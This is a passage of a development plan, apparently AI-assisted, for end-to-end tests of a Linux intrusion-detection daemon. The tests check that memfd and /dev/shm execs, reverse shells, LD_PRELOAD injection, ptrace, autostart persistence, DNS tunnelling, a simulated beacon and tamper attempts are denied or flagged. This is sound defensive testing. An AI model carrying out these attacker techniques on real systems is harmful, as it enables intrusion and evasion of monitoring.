s4-v2 4.3 step 2: "Detection rows, each its own test: memfd, `/dev/shm`, `/tmp`, `/var/tmp` and deleted-file execs; reverse shell (frozen, released, killed)". Core spec §14: `exec-memfd` denied; `exec-shm` denied; `exec-tmp` would-deny, still runs (for `/var/tmp` too since S5 §3.4); `exec-deleted` denied; `reverse-shell` frozen, `release` and `kill` work. All run as the test user in a scope of the user's own manager. s4-v2 4.2's effect: a denied row's helper exits 3 with `exec errno=1` and never prints its marker; a would-deny row prints it; a freeze row reads `cgroup.freeze` 1, then `release` thaws and `kill` empties it. Binding amendment 5: the reverse shells' quarantine records name their scope and set no deadline.

- [ ] **Step 1: Write the failing test**

Append to the `test_sentinel.py` section of `tests/e2e/test_gauntlet_unit.py`:

```python
# Spec 4.3's rows, in its order; each task that adds rows extends the list.
GAUNTLET_ROWS = [
    "test_100_a_fresh_install_starts_quiet_and_the_beacon_starts",
    "test_201_a_memfd_exec_is_denied",
    "test_202_an_exec_from_dev_shm_is_denied",
    "test_203_an_exec_from_tmp_would_be_denied_and_runs",
    "test_204_an_exec_from_var_tmp_would_be_denied_and_runs",
    "test_205_an_exec_of_a_deleted_file_is_denied",
    "test_206_reverse_shells_are_frozen_then_released_or_killed",
]


def test_the_gauntlet_runs_spec_4_3s_rows_in_order() -> None:
    assert gauntlet_tests() == GAUNTLET_ROWS
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k spec_4_3s_rows`
Expected: FAIL — the suite has only `test_100_…`.

- [ ] **Step 2: Add the rows**

Append to `tests/e2e/test_sentinel.py`:

```python
# --- 2. Detection rows ---------------------------------------------------------------------


def test_201_a_memfd_exec_is_denied(g: Gauntlet) -> None:
    """A memfd loader (memfd_create + fexecve) run by the user: exec-memfd, denied (EPERM)."""
    row = g.begin("201")
    res, out = g.run_helper(row, helper("memfd_exec", f"{BIN}/marker", row.token))
    assert_refused(res, out)
    g.watch.wait(row, [Expect("exec-memfd", "denied")])


def test_202_an_exec_from_dev_shm_is_denied(g: Gauntlet) -> None:
    """A binary the user copied to /dev/shm and runs: exec-shm, denied."""
    row = g.begin("202")
    path = f"/dev/shm/{row.token}"
    try:
        g.install_marker(path)
        res, out = g.run_helper(row, helper("try_exec", path, row.token))
        assert_refused(res, out)
        g.watch.wait(row, [Expect("exec-shm", "denied")])
    finally:
        g.shell.run(f"rm -f {path}")


def test_203_an_exec_from_tmp_would_be_denied_and_runs(g: Gauntlet) -> None:
    """A binary the user runs from /tmp: exec-tmp is an audit rule, so the alert says
    would-deny and the marker prints."""
    row = g.begin("203")
    path = f"/tmp/{row.token}"
    try:
        g.install_marker(path)
        res, out = g.run_helper(row, helper("try_exec", path, row.token))
        assert_ran(res, out)
        g.watch.wait(row, [Expect("exec-tmp", "would-deny")])
    finally:
        g.shell.run(f"rm -f {path}")


def test_204_an_exec_from_var_tmp_would_be_denied_and_runs(g: Gauntlet) -> None:
    """(S5 §3.4) /var/tmp is a btrfs subvolume of its own, nested in the fresh root (inode 256),
    so exec-tmp's exe_on matches it: would-deny, and the marker runs."""
    assert g.shell.check("stat -c %i /var/tmp") == "256"
    row = g.begin("204")
    path = f"/var/tmp/{row.token}"
    try:
        g.install_marker(path)
        res, out = g.run_helper(row, helper("try_exec", path, row.token))
        assert_ran(res, out)
        g.watch.wait(row, [Expect("exec-tmp", "would-deny")])
    finally:
        g.shell.run(f"rm -f {path}")


def test_205_an_exec_of_a_deleted_file_is_denied(g: Gauntlet) -> None:
    """An unlinked O_TMPFILE in the user's home, executed through /proc/self/fd: exec-deleted,
    denied."""
    row = g.begin("205")
    res, out = g.run_helper(row, helper("tmpfile_exec", HOME, f"{BIN}/marker", row.token))
    assert_refused(res, out)
    g.watch.wait(row, [Expect("exec-deleted", "denied")])


def test_206_reverse_shells_are_frozen_then_released_or_killed(g: Gauntlet) -> None:
    """bash -i over /dev/tcp and a Python pty shell, run by the user with fds 0-2 on a TCP
    socket to the host: reverse-shell freezes each — cgroup.freeze reads 1, the shell is in
    the quarantine, and its record names the user's scope as its origin with no deadline (S5
    §2.3: only a service's process gets one). The first is released: its cgroup and record go
    and it runs again, reads its destroyed socket and exits. The second is killed: its cgroup
    empties. No quarantine-expired is raised."""
    row = g.begin("206")
    q = g.freeze_user_shell(row, "revshell_bash.sh")
    try:
        g.assert_frozen(q, service=False)
        assert g.shell.check(f"sentinel quarantine release {q.id}") == f"released {q.id}"
        g.assert_released(q)
        g.watch.absent(row, [Expect("quarantine-expired")])
    finally:
        g.shell.run(stop_unit_cmd(f"{row.token}.scope", q.unit, user=USER))

    row = g.begin("206")
    q = g.freeze_user_shell(row, "revshell_py.sh")
    try:
        g.assert_frozen(q, service=False)
        assert g.shell.check(f"sentinel quarantine kill {q.id}") == f"killed {q.id}"
        g.assert_killed(q)
        g.watch.absent(row, [Expect("quarantine-expired")])
    finally:
        g.shell.run(stop_unit_cmd(f"{row.token}.scope", q.unit, user=USER))
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `87 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `7 tests collected …`.

- [ ] **Step 4: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): gauntlet rows for memfd, /dev/shm, /tmp, /var/tmp, deleted-file execs, reverse shells

Each as the user, in a scope of the user's manager: the denied ones exit 3 with
exec errno=1 and no marker, /tmp and /var/tmp print their marker under
exec-tmp's would-deny. Reverse shells are frozen with a scope origin and no
deadline, then released or killed (S5 §4.3 step 2).

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 19: Detection rows — `ld-preload`/`LD_AUDIT`, ptrace, input and `uinput`, listener, persistence, DNS tunnel, then the beacon

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (append seven rows)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS`)

s4-v2 4.3 step 2: "`ld-preload`/`LD_AUDIT` on a short-lived binary; ptrace attach; input device and `uinput`; user listener; `persistence-write` through a symlinked path; DNS tunnel; and last the beacon detector (host counted ≥ 6 accepts)". The ld rows prove S5 §3.2 (the environment is read at exec commit, so `/usr/bin/true` exiting at once still alerts) and the narrowed rule (a library outside `/usr`); the persistence row proves §3.3 (the refused write is matched by the refusing mount, so a path spelled through a symlink still matches). `ptrace-other` runs as root against the user's process; `/dev/uinput` is root's; the keyboard is opened by the user, who is in `input`. The DNS row's alert names a registered domain, not a process: the domain holds the row's token (`g212-….test`, a registered domain under psl's default rule), so `Row.carries` keys it. The beacon's row took its cursor at the quiet start; it stops here.

- [ ] **Step 1: Extend the list**

Append to `GAUNTLET_ROWS` in `tests/e2e/test_gauntlet_unit.py`:

```python
    "test_207_ld_preload_and_ld_audit_on_a_short_lived_binary_alert",
    "test_208_a_root_ptrace_attach_to_an_unrelated_process_alerts",
    "test_209_the_keyboard_and_uinput_opens_alert",
    "test_210_a_user_listener_on_all_addresses_alerts",
    "test_211_a_write_through_a_symlink_into_a_home_bind_alerts",
    "test_212_high_entropy_lookups_raise_the_dns_tunnel_detector",
    "test_213_the_simulated_beacon_raises_exec_tmp_and_the_beacon_detector",
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k spec_4_3s_rows`
Expected: FAIL.

- [ ] **Step 2: Add the rows**

Append to `tests/e2e/test_sentinel.py`:

```python
def test_207_ld_preload_and_ld_audit_on_a_short_lived_binary_alert(g: Gauntlet) -> None:
    """LD_PRELOAD=… /usr/bin/true and LD_AUDIT=… /usr/bin/true, run by the user with a library
    outside /usr: ld-preload for each, from the exec-commit record (S5 §3.2) — true has exited
    long before a /proc read could see it. The object does not exist: ld.so says so and true
    still runs."""
    for var in ("LD_PRELOAD", "LD_AUDIT"):
        row = g.begin("207")
        res = g.user(["/usr/bin/env", f"{var}={ASSETS}/none-{row.token}.so", "/usr/bin/true", row.token])
        assert res.rc == 0, res.output
        g.watch.wait(row, [Expect("ld-preload")])


def test_208_a_root_ptrace_attach_to_an_unrelated_process_alerts(g: Gauntlet) -> None:
    """Root attaches to the user's sleep, which is not its descendant: ptrace-other names the
    tracer."""
    row = g.begin("208")
    target = f"{row.token}-target"
    g.shell.check(user_cmd(USER, ["/usr/bin/sleep", "300"], unit=target, wait=False))
    try:
        pid = g.wait_main_pid(f"{target}.service", USER)
        res, out = g.run_helper(row, helper("ptrace_attach", str(pid), row.token), user=False)
        assert_ran(res, out)
        g.watch.wait(row, [Expect("ptrace-other")])
    finally:
        g.shell.run(stop_unit_cmd(f"{target}.scope", f"{target}.service", user=USER))


def test_209_the_keyboard_and_uinput_opens_alert(g: Gauntlet) -> None:
    """The virtio keyboard's /dev/input/event* opened by the user (who is in `input`):
    input-read. /dev/uinput opened by root: uinput-open."""
    keyboard = g.shell.run(sh(driver("devices.py", "keyboard"))).output
    assert keyboard.startswith("/dev/input/event"), (
        f"no QEMU Virtio Keyboard event device ({keyboard!r}): is -device virtio-keyboard-pci on QEMU's command line?"
    )
    row = g.begin("209")
    res, out = g.run_helper(row, helper("open_dev", keyboard, "r", row.token))
    assert_ran(res, out)
    g.watch.wait(row, [Expect("input-read")])

    g.shell.check("test -e /dev/uinput || modprobe uinput")
    row = g.begin("209")
    res, out = g.run_helper(row, helper("open_dev", "/dev/uinput", "rw", row.token), user=False)
    assert_ran(res, out)
    g.watch.wait(row, [Expect("uinput-open")])


def test_210_a_user_listener_on_all_addresses_alerts(g: Gauntlet) -> None:
    """A listener on 0.0.0.0, opened by the user: user-listener."""
    row = g.begin("210")
    res, out = g.run_helper(row, helper("listen_any", "0", row.token))
    assert_ran(res, out)
    g.watch.wait(row, [Expect("user-listener")])


def test_211_a_write_through_a_symlink_into_a_home_bind_alerts(g: Gauntlet) -> None:
    """The user writes ~/g211-…/g211-….desktop, where ~/g211-… is a symlink to the read-only
    bind ~/.config/autostart/: the write fails with EROFS, and persistence-write matches it by
    the refusing mount, not by the path as spelled (S5 §3.3)."""
    row = g.begin("211")
    link = f"{HOME}/{row.token}"
    try:
        g.user_check(["/usr/bin/ln", "-s", f"{HOME}/.config/autostart", link])
        res, out = g.run_helper(row, helper("try_write", "create", f"{link}/{row.token}.desktop", row.token))
        assert_refused(res, out, "open", EROFS)
        g.watch.wait(row, [Expect("persistence-write")])
    finally:
        g.shell.run(f"rm -f {link}")


def test_212_high_entropy_lookups_raise_the_dns_tunnel_detector(g: Gauntlet, net: HostNet) -> None:
    """50 lookups of random 24-character labels under g212-….test, through resolved pointed at
    the host's stub (S5 §4.1; DoT and DNSSEC off on the link): dns-tunnel names the domain, and
    the stub received at least the 50 queries — so the lookups went where the row sent them and
    nowhere else. The link is reverted afterwards."""
    row = g.begin("212")
    domain = f"{row.token}.test"
    link = g.shell.check("ip route show default | sed -n 's/.* dev \\([^ ]*\\).*/\\1/p' | head -n1")
    assert link, "no default route"
    try:
        for line in dns_setup(link, net.dns.port):
            g.shell.check(line)
        out = g.shell.check(sh(driver("dns_burst.py", "--count", "50", "--domain", domain)), 180)
        burst = json.loads(out.splitlines()[-1])
        assert (burst["sent"], burst["answered"]) == (50, 0), burst
        g.watch.wait(row, [Expect("dns-tunnel", event={"domain": domain})])
        assert net.dns.count_under(domain) >= 50, f"the stub saw {net.dns.count_under(domain)} queries under {domain}"
    finally:
        for line in dns_teardown(link):
            g.shell.run(line)


def test_213_the_simulated_beacon_raises_exec_tmp_and_the_beacon_detector(g: Gauntlet, net: HostNet) -> None:
    """Checked last of the detection rows (4.3 step 2); needs test_100's beacon. The beacon
    started from /tmp raised exec-tmp (would-deny) at its exec and the beacon detector on its
    5 s ± 10 % connects; its own log, timestamped in the guest, and the host's accept count —
    never the guest's attempts — show at least six connections. Then it stops."""
    beacon = g.beacon
    assert beacon is not None, "the beacon never started (test_100)"
    g.row = beacon.row
    try:
        g.watch.wait(beacon.row, [Expect("exec-tmp", "would-deny"), Expect("beacon")], timeout=120)
        report = json.loads(g.shell.check(sh(driver("beacon_report.py", beacon.log))).splitlines()[-1])
        problems = beacon_problems(report, net.beacon.accepted, beacon.pid)
        assert not problems, "\n".join(problems)
    finally:
        g.stop_beacon()
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `87 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `14 tests collected …`.

- [ ] **Step 4: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): gauntlet rows for ld-preload, ptrace, input, listener, persistence, DNS, beacon

LD_PRELOAD and LD_AUDIT on a /usr/bin/true that exits at once (S5 §3.2); a
write through a symlink into ~/.config/autostart fails with EROFS and still
raises persistence-write (S5 §3.3); resolved pointed at the host's stub sees
the tunnel; the beacon is checked last by host accepts (S5 §4.3 step 2).

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 20: S5a re-check rows — nested `/var/tmp` subvolume, user namespace, PrivateTmp, module sources, a service's deadline, live config

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (the live-config constants; six rows)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS`; one new test)

s4-v2 4.3 step 3: "exec from a nested subvolume under `/var/tmp` still matches; `/dev/shm` exec inside `unshare -Urm` matches; a `PrivateTmp` service exec from `/usr` is allowed while the lockdown checks run; module sources (a `/usr` module load silent); a frozen `system.slice` service killed after `service_freeze_timeout`; a tighten-only config change applied live, a loosening one reported '(after reboot)'." Binding amendment 8: the PrivateTmp exec from `/usr` *during a lockdown* is the SysRq probe's (Task 23); `test_303` runs the same service shape outside one (its `/tmp` exec matches `exec-tmp`, its `/usr` exec raises nothing). The module row also proves `module-autoload-user` (S5 §3.5, the effective uid since §3's review F6). The live-config row uses `sentinel load-generation` with the booted generation's rules and an edited copy of its `sentinel.toml` — no download (binding amendment 4), and `/etc` keeps the booted file, so a restart later in this boot is told nothing different. Its tightening's effect: a second frozen service dies 10 s after its freeze; its loosening's: test_600's lockdown still arms 5 s after the kill.

- [ ] **Step 1: Write the failing tests**

Append to `GAUNTLET_ROWS`:

```python
    "test_301_an_exec_from_a_nested_subvolume_under_var_tmp_still_matches",
    "test_302_a_dev_shm_exec_in_a_user_namespace_is_denied",
    "test_303_a_private_tmp_service_matches_its_tmp_and_runs_usr_silently",
    "test_304_a_usr_module_load_is_silent_and_a_users_autoload_alerts",
    "test_305_a_frozen_system_service_is_killed_at_its_deadline",
    "test_306_live_config_tightens_now_and_loosens_after_reboot",
```

and append to the `test_sentinel.py` section of `tests/e2e/test_gauntlet_unit.py`:

```python
def test_the_live_config_edit_tightens_one_field_and_loosens_another(tmp_path: Path) -> None:
    import tomllib

    from .test_sentinel import LATER_LINE, LIVE_CONFIG_EDIT, NOW_LINE

    # The rendered file as aios-render writes it (toml::to_string_pretty after the header).
    rendered = tmp_path / "sentinel.toml"
    rendered.write_text(
        '# Written by aios. Do not edit.\nenable = true\nrules = "sentinel/rules"\nlockdown_after = "5s"\n'
        'storm_brake = 5\nnever_act_on = [\n    "systemd-*.service",\n    "dbus-broker.service",\n]\n'
        'bpf_loaders = []\nservice_freeze_timeout = "30s"\n\n[beacon]\nmin_connects = 6\n'
    )

    out = subprocess.run(["sh", "-c", f"{LIVE_CONFIG_EDIT} {rendered}"], capture_output=True, text=True, check=True).stdout

    parsed = tomllib.loads(out)
    assert (parsed["lockdown_after"], parsed["service_freeze_timeout"], parsed["storm_brake"]) == ("10s", "10s", 5)
    assert len(out.splitlines()) == len(rendered.read_text().splitlines())
    # sentinel_rules::diff::config_summary, in field order: lockdown_after first.
    assert LATER_LINE == "[sentinel] lockdown_after 5s → 10s (after reboot)"
    assert NOW_LINE == "[sentinel] service_freeze_timeout 30s → 10s (now)"
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'spec_4_3s_rows or live_config_edit'`
Expected: 2 failed — the list, and `ImportError: cannot import name 'LATER_LINE'`.

- [ ] **Step 2: Add the constants and the rows**

In `tests/e2e/test_sentinel.py`, after the `LIVE_CONFIG_DIR = …` line, add:

```python
# test_306's edit of the rendered sentinel.toml: one field tightened (applied now), one
# loosened (after a reboot). The default manifest has no [sentinel]: the defaults are rendered.
LIVE_CONFIG_EDIT = (
    "sed -e 's/^lockdown_after = \"5s\"$/lockdown_after = \"10s\"/'"
    " -e 's/^service_freeze_timeout = \"30s\"$/service_freeze_timeout = \"10s\"/'"
)
LATER_LINE = "[sentinel] lockdown_after 5s → 10s (after reboot)"
NOW_LINE = "[sentinel] service_freeze_timeout 30s → 10s (now)"
```

and append:

```python
# --- 3. S5a re-checks on the installed system ----------------------------------------------


def test_301_an_exec_from_a_nested_subvolume_under_var_tmp_still_matches(g: Gauntlet) -> None:
    """(S5 §3 review F1) The user makes a btrfs subvolume inside /var/tmp — itself a nested
    subvolume — and runs a binary from it: exe_on follows the nesting up to /var/tmp, so
    exec-tmp still matches (would-deny) and the marker runs."""
    row = g.begin("301")
    sub = f"/var/tmp/{row.token}"
    try:
        g.user_check(["/usr/bin/btrfs", "subvolume", "create", sub])
        assert g.shell.check(f"stat -c %i {sub}") == "256", f"{sub} is not a subvolume root"
        g.install_marker(f"{sub}/marker")
        res, out = g.run_helper(row, helper("try_exec", f"{sub}/marker", row.token))
        assert_ran(res, out)
        g.watch.wait(row, [Expect("exec-tmp", "would-deny")])
    finally:
        g.shell.run(f"btrfs subvolume delete {sub} || rm -rf {sub}")


def test_302_a_dev_shm_exec_in_a_user_namespace_is_denied(g: Gauntlet) -> None:
    """(S5 §3.1) The user runs a /dev/shm binary inside `unshare -Urm`, a mount-namespace copy
    with new mount ids: exec-shm matches the filesystem and still denies."""
    row = g.begin("302")
    path = f"/dev/shm/{row.token}"
    try:
        g.install_marker(path)
        res, out = g.run_helper(row, ["/usr/bin/unshare", "-Urm", *helper("try_exec", path, row.token)])
        assert_refused(res, out)
        g.watch.wait(row, [Expect("exec-shm", "denied")])
    finally:
        g.shell.run(f"rm -f {path}")


def test_303_a_private_tmp_service_matches_its_tmp_and_runs_usr_silently(g: Gauntlet) -> None:
    """(S5 §3.1) A PrivateTmp=yes, ProtectSystem=strict service — a mount namespace of its own,
    its /tmp a bind of a directory on the host's /tmp — runs /usr/bin/true, then a binary from
    its /tmp: exec-tmp matches the second (would-deny) and nothing else carries the row. The
    file never shows in the host's /tmp. The same service shape during a lockdown is the SysRq
    probe's (binding amendment 8)."""
    row = g.begin("303")
    inner = (
        f"/usr/bin/install -m 0755 {BIN}/marker /tmp/{row.token} && /usr/bin/true {row.token}"
        f" && exec {BIN}/try_exec /tmp/{row.token} {row.token}"
    )
    res = g.shell.run(
        system_unit_cmd(
            ["/usr/bin/sh", "-c", inner], unit=row.token, properties=["PrivateTmp=yes", "ProtectSystem=strict"], wait=True
        ),
        120,
    )
    out = parse_helper(res.output, row.token)
    row.pids.update(out.pids)
    assert_ran(res, out)
    g.shell.check(f"test ! -e /tmp/{row.token}")
    g.watch.wait(row, [Expect("exec-tmp", "would-deny")])


def test_304_a_usr_module_load_is_silent_and_a_users_autoload_alerts(g: Gauntlet) -> None:
    """(S5 §3.5) Root's modprobe of a module from /usr that is not loaded yet loads it and
    raises nothing: module-load fires only for memory loads and files off /usr's filesystem.
    The user asking for sockets of families no loaded module provides makes the kernel request
    their modules in the user's context: module-autoload-user names the user's process."""
    module = g.shell.run(sh(driver("devices.py", "spare-module"))).output
    assert module, "no unloaded module from /usr to try (nlmon, vcan, dummy, ifb)"
    row = g.begin("304")
    try:
        res = g.run_as_pid(row, ["modprobe", module])
        assert res.rc == 0, res.output
        g.shell.check(f"test -d /sys/module/{module}")
        g.watch.absent(row, [Expect("module-load"), Expect("module-autoload-user")])
    finally:
        g.shell.run(f"modprobe -r {module}")

    row = g.begin("304")
    res, out = g.run_helper(row, driver("autoload.py", row.token))
    assert res.rc == 0 and out.ok, res.output
    g.watch.wait(row, [Expect("module-autoload-user")])


def test_305_a_frozen_system_service_is_killed_at_its_deadline(g: Gauntlet) -> None:
    """(S5 §2.3) The reverse shell as a system.slice service, run there deliberately (S5 §4.1):
    frozen with a deadline in its record, then killed service_freeze_timeout (30 s) after the
    freeze with quarantine-expired, timed by the two alerts' timestamps; its unit ends."""
    row = g.begin("305")
    q = g.freeze_system_service(row)
    g.assert_frozen(q, service=True)
    took = g.await_expiry(row, q, timeout=60)
    assert 29 <= took <= 36, f"killed {took:.1f} s after the freeze, want service_freeze_timeout (30 s)"
    g.assert_unit_ended(q)


def test_306_live_config_tightens_now_and_loosens_after_reboot(g: Gauntlet) -> None:
    """(S5 §2.4) sentinel load-generation sends the booted generation's rules with an edited
    sentinel.toml: service_freeze_timeout 30s → 10s (stricter: now) and lockdown_after 5s → 10s
    (looser: after a reboot). The daemon words both lines as aios plan would, raises
    config-changed naming the row's commit, and the tightening takes effect: the next frozen
    service is killed 10 s after its freeze. The loosening's proof is test_600's: the lockdown
    still arms 5 s after the kill."""
    shell = g.shell
    row = g.begin("306")
    d = LIVE_CONFIG_DIR
    shell.check(
        f"rm -rf {d} && mkdir -p {d}/rules && cp /etc/aios/sentinel/rules.d/*.toml {d}/rules/"
        f" && {LIVE_CONFIG_EDIT} /etc/aios/sentinel/sentinel.toml >{d}/sentinel.toml"
    )
    out = shell.check(f"sentinel load-generation {GEN} {d}/rules --config {d}/sentinel.toml --commit {row.token}")
    assert out.splitlines() == [LATER_LINE, NOW_LINE], out
    g.watch.wait(row, [Expect("config-changed", event={"generation": GEN, "commit": row.token})], timeout=60)

    svc = g.begin("306")
    q = g.freeze_system_service(svc)
    g.assert_frozen(q, service=True)
    took = g.await_expiry(svc, q, timeout=40)
    assert 9 <= took <= 16, f"killed {took:.1f} s after the freeze, want the new service_freeze_timeout (10 s)"
    g.assert_unit_ended(q)
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `88 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `20 tests collected …`.

- [ ] **Step 4: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): gauntlet re-checks of S5 §2-§3 on the installed system (S5 §4.3 step 3)

A nested subvolume under /var/tmp and a namespaced /dev/shm exec still match;
a PrivateTmp service's /tmp exec matches and its /usr exec is silent; a /usr
module load is silent and a user's autoload alerts; a frozen system service is
killed at 30 s; a live config tightens now (the next one dies at 10 s) and
loosens after reboot, through sentinel load-generation (no download).

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Task 21: The refusal sweep — every tamper path, one table, the daemon untouched

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (append section 4)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS`)

s4-v2 4.3 step 4: "Refusal sweep (one table-driven test, each case refused with its alert and the daemon untouched)" over `rows.REFUSALS` (Task 15). A case refused by the self-guard must show its effect (the helper's step and EPERM, or the stock command's failure) and its critical `self-guard` alert, keyed by the actor's pid — PID 1 for `systemctl kill`, which makes the manager send the signal. `systemctl stop` of the unit and, since Task 1, of `aios_sentinel.slice` is refused by systemd before anything reaches the daemon: the case asserts the refusal and that PID 1 sent no signal (no alert). After every case the same daemon runs, active, unfrozen, `ok`. Every case runs; failures are reported together, each with its own cursor's evidence.

- [ ] **Step 1: Extend the list**

Append to `GAUNTLET_ROWS`:

```python
    "test_400_every_tamper_path_is_refused_and_the_daemon_untouched",
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k spec_4_3s_rows`
Expected: FAIL.

- [ ] **Step 2: Add the sweep**

Append to `tests/e2e/test_sentinel.py`:

```python
# --- 4. Refusal sweep ----------------------------------------------------------------------


def refuse(g: Gauntlet, row: Row, case: Refusal, values: dict[str, str]) -> None:
    """One case of the sweep: its effect, then its alert — or, when systemd refuses first, no
    signal from PID 1 at all."""
    argv = [fill(word, values) for word in case.argv]
    if case.setup:
        g.shell.check(fill(case.setup, values))

    def from_pid1(alert: dict) -> bool:
        return (alert.get("process") or {}).get("pid") == 1

    if case.kind == "systemd":
        res = g.shell.run(sh(argv))
        assert res.rc != 0 and case.output in res.output, f"`{sh(argv)}` exited {res.rc}:\n{res.output}"
        g.watch.absent(row, [Expect("self-guard", where=from_pid1)])
        return
    if case.kind == "manager":
        g.shell.run(sh(argv))  # systemctl's own status is the manager's business: the alert is the proof
        g.watch.wait(row, [Expect("self-guard", "denied", event={"guard": case.guard}, where=from_pid1)])
        return
    if case.kind == "command":
        res = g.run_as_pid(row, argv)
        assert res.rc != 0 and case.output.lower() in res.output.lower(), f"`{sh(argv)}` exited {res.rc}:\n{res.output}"
    elif case.kind == "maps":
        res, out = g.run_helper(row, argv, user=False)
        assert res.rc == 0 and out.ok, res.output
        assert map_refusals(res.output), f"root opened every map by id:\n{res.output}"
    else:
        res, out = g.run_helper(row, argv, user=False)
        assert_refused(res, out, case.step)
    g.watch.wait(row, [Expect("self-guard", "denied", event={"guard": case.guard})])


def test_400_every_tamper_path_is_refused_and_the_daemon_untouched(g: Gauntlet) -> None:
    """(4.3 step 4) One table-driven sweep (rows.REFUSALS): each case is refused — by the
    self-guard with its critical alert, keyed by the actor's pid (PID 1 for systemctl kill), or
    by systemd before anything reaches the daemon (systemctl stop of the unit and, since S5
    §4.0, of aios_sentinel.slice: no signal, no alert) — and after each the same daemon runs,
    active, unfrozen, ok. Every case runs; the failures are reported together."""
    pid = g.daemon_pid()
    cgroup = f"/sys/fs/cgroup{g.shell.check(unit_prop_cmd(UNIT, 'ControlGroup'))}"
    assert cgroup.endswith(f"/{SLICE}/{UNIT}"), cgroup
    pin = g.shell.check("find /sys/fs/bpf/aios-sentinel -mindepth 1 ! -type d | head -n1")
    assert pin, "no pin under /sys/fs/bpf/aios-sentinel"
    failures: list[str] = []
    for case in REFUSALS:
        row = g.begin("400")
        values = {
            "pid": str(pid), "cgroup": cgroup, "slice": f"/sys/fs/cgroup/{SLICE}", "store": STORE, "pin": pin,
            "token": row.token, "dest": f"/sys/fs/cgroup/{row.token}", "view": f"/tmp/{row.token}-view",
            "link": f"/var/log/{row.token}",
        }
        try:
            refuse(g, row, case, values)
            g.assert_daemon_unchanged(pid)
        except AssertionError as err:
            failures.append(f"{case.name}: {err}")
            resync(g.shell)
        finally:
            if case.cleanup:
                g.shell.run(fill(case.cleanup, values))
    assert not failures, f"{len(failures)} of {len(REFUSALS)} cases failed:\n\n" + "\n\n".join(failures)
    assert "alert chain is intact" in g.shell.check("sentinel verify")
```

- [ ] **Step 3: Run the unit tests and collect the suite**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `88 passed`.

Run: `$PYTEST -p no:cacheprovider --collect-only -q tests/e2e/test_sentinel.py | tail -n 1`
Expected: `21 tests collected …`.

- [ ] **Step 4: Commit**

```bash
make check
git add tests/e2e/test_sentinel.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's refusal sweep, one table, the daemon untouched (S5 §4.3 step 4)

22 tamper paths: each refused by the self-guard with its critical alert keyed
by the actor (PID 1 for systemctl kill), or by systemd with no signal at all
(systemctl stop of the unit and, since S5 §4.0, of its slice). After every case
the same daemon runs, active, unfrozen and ok; the chain verifies.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 22: The budget row

**Files:**
- Modify: `tests/e2e/test_sentinel.py` (append section 5)
- Modify: `tests/e2e/test_gauntlet_unit.py` (`GAUNTLET_ROWS`)

s4-v2 4.3 step 5: "Budget, after the beacon stops: `sentineld` idle CPU < 1 % over 60 s, RSS ≤ 64 MiB." **Risky (binding amendment 11):** both rings are mapped (`EVENTS` 8 MiB, `COMMITS` 4 MiB) and their pages count in `VmRSS` as `RssFile` once touched; §3's debug-build storm measured ~68.6 MB. The row asserts §13's budget unchanged and names the breakdown when it fails; `build/e2e/gauntlet/budget.json` keeps the numbers either way, for Task 26's §17.11 line. A failure here goes to the controller with the breakdown; the assertion is not loosened in the harness.

- [ ] **Step 1: Extend the list**

Append to `GAUNTLET_ROWS`:

```python
    "test_500_the_idle_daemon_stays_within_its_budget",
```

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k spec_4_3s_rows`
Expected: FAIL.

- [ ] **Step 2: Add the row**

Append to `tests/e2e/test_sentinel.py`:

```python
# --- 5. Budget -----------------------------------------------------------------------------


def test_500_the_idle_daemon_stays_within_its_budget(g: Gauntlet, net: HostNet) -> None:
    """(4.3 step 5, core spec §13) With the beacon stopped (test_213), sentineld's CPU over 60 s
    — its unit cgroup's cpu.stat — stays under 1 % of one core and its VmRSS at most 64 MiB,
    the EVENTS and COMMITS ring mappings included (binding amendment 11). The measurement
    itself raises no alert. Writes build/e2e/gauntlet/budget.json."""
